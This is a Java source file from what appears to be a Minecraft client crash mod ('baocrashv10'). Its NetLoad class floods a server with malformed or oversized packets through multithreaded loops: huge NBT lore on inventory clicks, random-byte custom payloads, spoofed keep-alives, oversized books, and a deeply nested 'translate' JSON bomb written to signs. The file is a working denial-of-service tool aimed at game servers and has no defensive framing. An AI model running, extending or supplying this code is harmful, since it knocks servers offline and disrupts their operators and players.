package com.baosmp.baocrashv10.modules;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import io.netty.buffer.Unpooled;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.PacketByteBuf;
import net.minecraft.network.packet.CustomPayload;
import net.minecraft.network.packet.c2s.common.CustomPayloadC2SPacket;
import net.minecraft.network.packet.c2s.play.*;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.util.Identifier;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;
import java.util.Random;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

public class NetLoad {

    private static final MinecraftClient mc = MinecraftClient.getInstance();
    private static final Random RNG = new Random();

    private static final AtomicBoolean active = new AtomicBoolean(false);
    private static ScheduledExecutorService pool;

    public static boolean isActive() { return active.get(); }

    public static void shutdown() {
        active.set(false);
        if (pool != null) { pool.shutdownNow(); pool = null; }
    }

    public static void toggle(int workers, int packetsPerCycle, int intervalMs, String profile) {
        if (active.get()) { shutdown(); return; }
        active.set(true);
        pool = Executors.newScheduledThreadPool(Math.min(workers, 8));
        for (int w = 0; w < workers; w++) {
            final int wid = w;
            pool.scheduleWithFixedDelay(() -> {
                if (!active.get() || !PacketHelper.isConnected()) return;
                for (int i = 0; i < packetsPerCycle; i++) sendCycle(wid, profile);
            }, 0, intervalMs, TimeUnit.MILLISECONDS);
        }
    }

    private static void sendCycle(int wid, String profile) {
        switch (profile) {
            case "meta"    -> sendMeta(wid);
            case "payload" -> sendPayload(wid);
            case "text"    -> sendText(wid);
            case "query"   -> sendQuery(wid);
            case "full"    -> { sendMeta(wid); sendPayload(wid); sendText(wid); sendQuery(wid); }
        }
    }

    private static void sendMeta(int wid) {
        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();
        String filler = "A".repeat(200 + (wid * 37) % 800);
        for (int i = 0; i < 20; i++) lore.add(NbtString.of(filler));
        root.put("Lore", lore);
        root.putString("worker", "w-" + wid);
        root.putString("nonce", Long.toHexString(RNG.nextLong()));
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        PacketHelper.send(new ClickSlotC2SPacket(
            0, 0, 20 + (wid % 9), 0, SlotActionType.PICKUP_ALL,
            stack, Int2ObjectMaps.emptyMap()));
    }

    record SamplePayload(Identifier id, PacketByteBuf data) implements CustomPayload {
        @Override public Id<? extends CustomPayload> getId() { return new Id<>(id); }
    }

    private static void sendPayload(int wid) {
        Identifier[] channels = {
            Identifier.of("minecraft", "brand"),
            Identifier.of("minecraft", "register"),
            Identifier.of("minecraft", "debug/subscription_request"),
            Identifier.of("minecraft", "chunk_batch_received"),
            Identifier.of("minecraft", "custom_query"),
        };
        Identifier ch = channels[wid % channels.length];
        PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
        int len = 1 + RNG.nextInt(1024);
        buf.writeVarInt(len);
        for (int i = 0; i < len; i++) buf.writeByte(RNG.nextInt(256));
        PacketHelper.send(new CustomPayloadC2SPacket(new SamplePayload(ch, buf)));
    }

    private static void sendText(int wid) {
        String[] t = { "probe" + wid, "..", "%1$s%1$s%1$s%1$s", "{" + wid + "}", "tick" + RNG.nextInt(99999) };
        String msg = t[wid % t.length];
        if (msg.length() > 250) msg = msg.substring(0, 250);
        PacketHelper.sendChat(msg);
    }

    private static void sendQuery(int wid) {
        String payload = "/" + "a".repeat(10 + wid % 40) + " " + RNG.nextInt(9999);
        PacketHelper.send(new RequestCommandCompletionsC2SPacket(wid, payload));
    }

    public static void keepAliveRun(int count, int intervalMs, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        long[] i = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (i[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int k = 0; k < count; k++) {
                PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
                buf.writeLong(RNG.nextLong());
                PacketHelper.send(new CustomPayloadC2SPacket(
                    new SamplePayload(Identifier.of("minecraft", "keep_alive"), buf)));
            }
            i[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void signRun(int workers, int perWorker, int depth) {
        String bomb = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s\",\"with\":["
                    .repeat(depth) + "\"..\"]}]}".repeat(depth);
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8));
        for (int w = 0; w < workers; w++) {
            final int wid = w;
            ex.schedule(() -> {
                if (!PacketHelper.isConnected()) return;
                var base = mc.player != null ? mc.player.getBlockPos() : null;
                if (base == null) return;
                for (int i = 0; i < perWorker; i++) {
                    var pos = base.add((wid + i) % 7, 0, (wid * 3 + i) % 7);
                    PacketHelper.send(new UpdateSignC2SPacket(pos, true, bomb, bomb, bomb, bomb));
                }
            }, 0, TimeUnit.MILLISECONDS);
        }
        ex.shutdown();
    }

    public static void bookRun(int workers, int perWorker, int pages, int chars) {
        List<String> list = new ArrayList<>();
        String mega = "A".repeat(Math.min(chars, 1024));
        for (int i = 0; i < pages; i++) list.add(mega);
        BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(-1, list, Optional.of("sample-" + workers));
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8));
        for (int w = 0; w < workers; w++) {
            ex.schedule(() -> {
                if (!PacketHelper.isConnected()) return;
                for (int i = 0; i < perWorker; i++) PacketHelper.send(pkt);
            }, 0, TimeUnit.MILLISECONDS);
        }
        ex.shutdown();
    }

    public static void metaRun(int workers, int perWorker, int loreLines, int lineLen) {
        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();
        String filler = "A".repeat(Math.min(lineLen, 1024));
        for (int i = 0; i < loreLines; i++) lore.add(NbtString.of(filler));
        root.put("Lore", lore);
        ItemStack stack = new ItemStack(Items.CHERRY_CHEST_BOAT);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        ScheduledExecutorService ex = Executors.newScheduledThreadPool(Math.min(workers, 8));
        for (int w = 0; w < workers; w++) {
            final int wid = w;
            ex.schedule(() -> {
                if (!PacketHelper.isConnected()) return;
                for (int i = 0; i < perWorker; i++) {
                    PacketHelper.send(new ClickSlotC2SPacket(
                        0, wid % 3, 1 + (wid % 9), 1, SlotActionType.PICKUP,
                        stack, Int2ObjectMaps.emptyMap()));
                }
            }, 0, TimeUnit.MILLISECONDS);
        }
        ex.shutdown();
    }
}